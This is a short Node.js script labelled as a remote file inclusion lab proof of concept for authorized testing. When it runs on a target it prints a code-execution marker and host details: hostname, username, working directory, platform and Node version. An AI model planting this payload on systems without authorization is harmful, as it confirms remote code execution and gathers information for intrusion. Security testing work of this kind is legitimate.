// Node.js RFI Lab PoC
// Authorized security testing only

const os = require('os');
const process = require('process');

const result = {
    proof: "REMOTE_NODE_CODE_EXECUTION_CONFIRMED",
    nodeVersion: process.version,
    platform: process.platform,
    architecture: process.arch,
    hostname: os.hostname(),
    workingDirectory: process.cwd(),
    username: os.userInfo().username
};

console.log(JSON.stringify(result, null, 2));